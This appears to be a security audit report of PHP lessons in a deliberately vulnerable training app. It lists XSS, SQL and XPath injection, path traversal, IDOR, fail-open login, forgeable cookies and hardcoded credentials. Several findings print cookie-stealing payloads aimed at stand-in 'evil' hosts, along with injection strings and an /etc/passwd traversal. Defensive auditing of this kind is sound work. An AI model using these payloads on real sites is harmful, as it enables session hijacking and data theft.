
## challenges/single/AccessControlMatrix/index.php

### [HIGH] Reflected XSS via unsanitized POST input echoed into HTML
- **File**: `challenges/single/AccessControlMatrix/index.php:73-74`
- **CWE**: CWE-79
- **Evidence**:
```php
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
...
$this->htmlContent .= $string;
```
- **Explanation**: `$_POST['user']` and `$_POST['resource']` are interpolated directly into HTML without `htmlspecialchars()` or any output encoding, then appended to the lesson page content. An attacker can craft a POST request with `user=<script>document.location='http://evil/?c='+document.cookie</script>` (or `resource=<img src=x onerror=...>`) that executes in the browser of any victim who triggers/visits the response, enabling session hijacking, credential theft, or CSRF against the WebGoat application. Note `$_POST['user']` is also echoed even when the lookup fails (userId = -1), so the payload doesn't need to match a real user.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Missing server-side authorization on Delete action (business layer access control bypass)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91-105`
- **CWE**: CWE-285
- **Evidence**:
```
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {
        $loggedInUserRole = $this->getRole($loggedUser);
        if ($loggedInUserRole == "employee") {
            $this->setCompleted(true);
        }
        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The "Delete" button is only rendered for admins, but the server-side handler never checks the logged-in user's role before deleting. Any authenticated user (e.g. an employee) can send a POST request with `action=Delete&user=<arbitrary id>` and delete any other user, including admins/managers. The role check (line 100) is used only to mark the lesson complete, not to enforce authorization. Impact: complete account-destruction authorization bypass. The fix must enforce the admin role server-side before calling `deleteUser()`.

### [HIGH] IDOR: any authenticated user can view any user's sensitive data
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87-89, 202-243`
- **CWE**: CWE-639
- **Evidence**:
```
} elseif ($_POST['action'] == "View") {
    $this->showScreen3();
    return true;
```
```
private function showScreen3()
{
    $userDetails = $this->getUsers($_POST['user']);
```
- **Explanation**: The `View` action passes the client-supplied `$_POST['user']` directly to `getUsers()` without verifying that the logged-in user is authorized to view that record. Although the employee UI only shows their own ID as an option, an employee can tamper the POST parameter to view any other user's street, city, phone, salary, credit card number (`cc_no`) and card limit. Impact: mass disclosure of PII and financial data of all users.

### [MEDIUM] Reflected/stored XSS via unescaped user data in HTML output
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:129, 161, 181, 207-241`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "<option value='$user[id]'>$user[first_name] $user[last_name] ($user[role])</option>";
...
<h4 style="display:inline">Welcome '.$currentUserDetails["first_name"].'</h4>
```
- **Explanation**: Database fields (`first_name`, `last_name`, and all fields echoed in `showScreen3()`) are interpolated into HTML without `htmlspecialchars()` or any escaping. An attacker who can control stored user fields (e.g. a crafted account name) achieves stored XSS against every user viewing the user lists or profile screens, allowing session hijacking or action forgery within the application.

### [MEDIUM] Plaintext password storage and weak authentication
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:299-322, 263-267`
- **CWE**: CWE-256
- **Evidence**:
```
role varchar(30) not null, first_name varchar(50), last_name varchar(50), password varchar(50),
...
('employee', 'Larry', 'Stooge', 'larry', ...
```
- **Explanation**: Passwords are stored in plaintext and compared directly with `password = ?` in `validateLogin()`. Anyone with database read access (e.g. via SQL injection elsewhere or a backup leak) obtains every user's credentials. Also, login identifies users only by `id` and password with no rate limiting, allowing trivial credential guessing (all passwords equal the first name).

### [LOW] Session state trusts a client-influenced identity without binding
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:78`
- **CWE**: CWE-284
- **Evidence**:
```
$this->saveSessionData(self::SESSION_NAME, $_POST['user']);
```
- **Explanation**: The session stores only the user-supplied `user` value; subsequent authorization decisions (`getRole()`, self-delete comparison) rely entirely on this value. If this per-lesson session store can be manipulated (e.g. via a serialized-session tampering vector elsewhere in the framework), the role checks are trivially bypassed. Identity and role should be derived server-side from the authenticated principal, not from stored request input.

## challenges/single/FailOpenAuthentication/index.php

### [HIGH] Fail-open authentication bypass via uncaught exception
- **File**: `challenges/single/FailOpenAuthentication/index.php:78-91`
- **CWE**: CWE-288
- **Evidence**:
```php
try {
    if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
```
- **Explanation**: The credentials check runs inside a `try` block whose `catch` handler treats an exception as a successful login (it skips `deleteSessionData`, calls `setCompleted(true)`). Any error triggered during evaluation of the comparison — e.g., an attacker-supplied `username`/`password` that causes a type/error condition in the framework (or omitting the `password` parameter, causing an undefined-index error that surfaces as an exception) — results in the session data saved at line 76 being kept, so line 99 (`$this->getSessionData(self::SESSION_NAME)`) treats the attacker as logged in without ever supplying valid credentials. This is the classic "fail open" pattern: authentication fails *open* on error instead of closed.

### [MEDIUM] Reflected XSS via username echoed into HTML
- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<h4>Welcome $username.</h4><br>
```
- **Explanation**: `$username` comes directly from `$_POST['username']` (line 76) and is interpolated into HTML without `htmlspecialchars()` (contrast with `content.html` output at line 66, which is static). Because the fail-open bug lets an attacker log in with an arbitrary username, a payload such as `<script>alert(document.cookie)</script>` submitted as the username is rendered into the page for the victim's session, enabling session/credential theft.

## challenges/single/ForcedBrowsing/index.php

_No vulnerabilities found._

## challenges/single/ForgotPassword/index.php

### [MEDIUM] Reflected XSS in password recovery message
- **File**: `challenges/single/ForgotPassword/index.php:81-82`
- **CWE**: CWE-79
- **Evidence**:
```php
$message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
$this->htmlContent .= $message;
```
- **Explanation**: The `username` POST parameter is interpolated directly into HTML without any output encoding (`htmlspecialchars`). An attacker can submit `username` containing e.g. `<script>alert(document.cookie)</script>` or an `<img onerror=...>` payload (the username check fails, but that path also reaches the error message... in this branch the message is only built on success; however `addErrorMessage` rendering depends on the base class — the vulnerable sink here is line 81). Since the success path requires `username == "admin"`, exploitation via this exact sink is constrained to the literal string "admin", so the practical XSS impact is limited; still, user-controlled input is reflected into HTML without sanitization, which is a concrete unsafe pattern that becomes exploitable if the comparison logic changes or if `addErrorMessage` reflects input unsafely. Severity is reduced accordingly to MEDIUM due to the constrained sink.

## challenges/single/HTTPOnly/index.php

### [MEDIUM] Session cookie set without HttpOnly flag, enabling theft via XSS
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```php
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The cookie `unique2u`, which simulates a session identifier (`SESSION-123456678`), is set with the `httponly` parameter explicitly `false`. Any JavaScript running in the page context (e.g., via an injected or stored XSS in the same application) can read `document.cookie` and exfiltrate the session token, allowing session hijacking. This is the vulnerability the lesson is designed to demonstrate (the "true" branch at line 76 shows the fix), but in the default state the weakness is live and exploitable.

## challenges/single/HiddenFields/index.php

### [MEDIUM] Price and quantity trusted from client-controlled input (parameter tampering)
- **File**: `challenges/single/HiddenFields/index.php:63-70`
- **CWE**: CWE-602 (Client-Side Enforcement of Server-Side Security) / CWE-472
- **Evidence**:
```
$amountCharged = $_POST['quantity'] * $_POST['price'];
$this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

if ($_POST['price'] < 3000) {
    $this->setCompleted(true);
}
```
- **Explanation**: The purchase price is transmitted from the browser (in a hidden form field in `content.html`) and blindly trusted by the server. An attacker can intercept the request (e.g., with a proxy) and set `price` to an arbitrary value (or even a negative number, yielding a negative "amount charged" and potentially a refund/credit), purchasing items for any price they choose. This is the classic hidden-field price-tampering flaw; the server must derive prices from server-side data, never from user input.

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected XSS via unescaped user input echoed into HTML
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$userName = urldecode($_POST['username']);
...
$userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
...
$this->htmlContent .= " $userName";
```
- **Explanation**: The `username` POST parameter is URL-decoded and concatenated directly into `$htmlContent` without any HTML encoding. An attacker can submit `username=<script>document.location='http://evil.com/?c='+document.cookie</script>` (or `<img src=x onerror=...>`) and the payload is rendered as HTML in any victim's browser viewing the page, enabling session theft or defacement. The explicit conversion of `\n` to `<br>` confirms the value is intended to be rendered as raw HTML, guaranteeing injection. If the input contains a newline, the lesson is also marked complete, but the XSS works regardless.

## challenges/single/NumericSQLInjection/index.php

### [HIGH] SQL Injection via concatenated user input
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: `$_POST['station']` (line 106) is passed unvalidated and concatenated directly into the SQL query. An attacker can inject arbitrary SQL (e.g. `101 OR 1=1`, `UNION SELECT`, stacked statements depending on the DB driver) to dump or manipulate database contents. Use parameterized queries instead.

### [MEDIUM] Reflected XSS in query preview output
- **File**: `challenges/single/NumericSQLInjection/index.php:88-89`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "<div class='alert alert-warning'>
    SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: `$_POST['station']` is echoed into the HTML response without `htmlspecialchars()` escaping. An attacker can craft a POST request (e.g. `station=<script>alert(document.cookie)</script>`) that executes arbitrary JavaScript in the victim's browser in the context of the application session.

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Path traversal via unsanitized POST parameter allows arbitrary file read
- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```php
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    // Add pre tags so that file is displayed in actual format
    $this->htmlContent .= "$fileName<pre>";
    $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The user-supplied `file` parameter is concatenated directly to the allowed directory without sanitization. An attacker submits `file=../../../../etc/passwd` (or `..%2f..%2fetc%2fpasswd`) and `file_get_contents()` reads any file readable by the web server user, e.g. config files with database credentials, `/etc/shadow` if readable, or the application's own source containing secrets. The `strpos($fileName, "/")` check at line 95 only controls lesson completion, not access.

### [MEDIUM] Reflected XSS via `file` parameter
- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "$fileName<pre>";
```
- **Explanation**: The raw `$_POST['file']` value is echoed into the HTML response without `htmlspecialchars()` (as is `$file` in the `<option>` loop at line 77). An attacker can submit `file=<script>document.location='//evil.com/?c='+document.cookie</script>`; since it's a POST form, the attack requires tricking a victim into submitting a crafted form (e.g., via auto-submitting form on an attacker's site), resulting in session/cookie theft in the application's context. Note the check `strpos($fileName, "/") != false` (also line 95) is off-by-one: a filename starting with `/` at position 0 returns `0`, which is falsy and misses detection — a security-logic bug reinforcing the broken access control.

## challenges/single/SessionFixation/index.php

### [HIGH] Reflected/Stored XSS via unescaped email content echoed on stage 2
- **File**: `challenges/single/SessionFixation/index.php:148`
- **CWE**: CWE-79
- **Evidence**:
```
$this->saveSessionData(self::SESSION_STAGE1, $_POST['content']); //Save the email contents
...
private function showStage2($emailContent)
{
    $this->htmlContent .= file_get_contents(__DIR__."/stage2.html");
    $this->htmlContent .= $emailContent;
}
```
- **Explanation**: `$_POST['content']` is accepted from the user (only checked with `strpos` for `?SID=`), stored in the session, and later echoed into the HTML page without any escaping (`htmlspecialchars`) at line 148. An attacker who passes the `?SID=` check (e.g., submits `?SID=<script>alert(1)</script>`) gets arbitrary JavaScript injected into the page, which then renders for the user on every subsequent request while the lesson is at stage 2. This is a persistent (session-stored) XSS allowing session hijacking, credential theft, or defacement in the application's context.

### [LOW] Hardcoded credentials in source code
- **File**: `challenges/single/SessionFixation/index.php:34-35`
- **CWE**: CWE-798
- **Evidence**:
```
const USERNAME = "Jane";
const PASSWORD = "tarzan";
```
- **Explanation**: Valid credentials are hardcoded directly in the source (and even exposed in the hints at line 67). While this is an intentionally vulnerable training lesson, embedding plaintext credentials is a security weakness that should use per-instance configuration; any reuse of this pattern in production code leads to credential exposure.

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Trivially forgeable authentication cookie (broken authentication)
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:131-138`
- **CWE**: CWE-327
- **Evidence**:
```
private function encode($string)
{
    for ($i = 0; $i < strlen($string); $i++) {
        $string[$i] = chr(ord($string[$i]) + 1);
    }

    return strrev($string);
}
```
- **Explanation**: The "encoding" is a Caesar shift by +1 followed by string reversal — fully reversible without any secret. An attacker who knows the scheme (or brute-forces it) can compute `encode("alice" . "12345")` offline and set `AuthCookie` to that value, authenticating as `alice` without any credentials (lines 95–98 grant login and mark the lesson completed purely on the cookie).

### [HIGH] Hardcoded credentials and static salt
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:32-35`
- **CWE**: CWE-798
- **Evidence**:
```
const USERNAME1 = "webgoat";
const USERNAME2 = "owasp";
const USERNAME3 = "alice";
const SALT = "12345";
```
- **Explanation**: Valid usernames, passwords (identical to usernames, lines 71/74), and the cookie salt are hardcoded constants. Anyone with source access (or by guessing) can log in as any user or forge valid session tokens for all three accounts, including the privileged `alice` account.

### [MEDIUM] Cookie accepted without integrity signature / session binding
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:89-99`
- **CWE**: CWE-565
- **Evidence**:
```
if ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME1.self::SALT)) {
    $this->showWelcomeMessage(self::USERNAME1);
} elseif ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME2.self::SALT)) {
```
- **Explanation**: Authentication relies solely on a client-controlled cookie value with no HMAC, server-side session, or expiry. Cookies are deterministic (no per-session nonce), are never rotated, and are set without `HttpOnly`/`Secure` flags (lines 72, 75), so any captured or guessed token grants permanent re-usable access.

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath injection in login query
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: `$_POST['username']` and `$_POST['pass']` are interpolated directly into the XPath expression without sanitization or parameterization. An attacker can submit `username = ' or 'a'='a` (with any password, e.g. `' or 'a'='a`) to make the predicate always true, bypassing authentication and returning all employee records (login IDs, account numbers, salaries). Boolean-based blind extraction also allows dumping the entire XML document (e.g. via `' or starts-with(loginID,'a') or 'x'='x`), leading to full data disclosure and, per the lesson logic (`count($employees) > 1` → `$this->setCompleted(true)`), unintended challenge completion.

## challenges/single/XSS1/index.php

### [HIGH] Reflected XSS via unsanitized PIN in error message
- **File**: `challenges/single/XSS1/index.php:70-72`
- **CWE**: CWE-79
- **Evidence**:
```
if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
}
```
- **Explanation**: The `pin` parameter from `$_POST` is interpolated directly into the HTML response without any escaping (`htmlspecialchars`). An attacker submits e.g. `pin=<script>alert(document.cookie)</script>`, which fails the `is_numeric` check and is reflected verbatim into the page, executing attacker JavaScript in any user who triggers/visits the rendered response. Impact: cookie/session theft, credential harvesting, defacement. (Note: this is intentional in a deliberately vulnerable training lesson, but as source it is a real XSS.)

## challenges/single/XSS2/index.php

### [HIGH] Stored XSS — user-supplied message rendered without escaping
- **File**: `challenges/single/XSS2/index.php:65,78`
- **CWE**: CWE-79
- **Evidence**:
```
$this->addMessage($_POST['message']);
...
$this->htmlContent .= "<li>$message[message]</li>";
```
- **Explanation**: The attacker-controlled `$_POST['message']` is persisted to the database via `addMessage()` with no sanitization, and later interpolated directly into HTML at line 78 (`"<li>$message[message]</li>"`), with no `htmlspecialchars()` or output encoding. Any user (or anyone able to POST to this endpoint) can store a payload such as `<script>document.location='//evil/?c='+document.cookie</script>`, which executes in the browser of every user who views the lesson page — enabling session hijacking, credential theft, or defacement. Even if intentionally part of the lesson design, the stored payload affects all visitors of the application and is a genuine stored XSS in the deployed code.

## challenges/single/XSS3/index.php

### [MEDIUM] Unsanitized user input rendered as message content (stored XSS)
- **File**: `challenges/single/XSS3/index.php:62`
- **CWE**: CWE-79
- **Evidence**:
```php
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
- **Explanation**: The raw `$_POST['message']` value is passed directly to `addMessage()`, which stores and later renders it in lesson pages without HTML encoding (evidenced by hints noting only the fragment-based DOM XSS is blocked). Any user can submit `<script>...` payloads that execute in the browsers of other users viewing the message board — a stored XSS leading to session hijacking or defacement. Input should be escaped with `htmlspecialchars($msg, ENT_QUOTES, 'UTF-8')` before storage/rendering.

Note: this file is a deliberately vulnerable training lesson (the DOM-XSS in `content.html` fragment is the lesson goal), so the finding may be by design; in a production codebase it would be a real vulnerability.
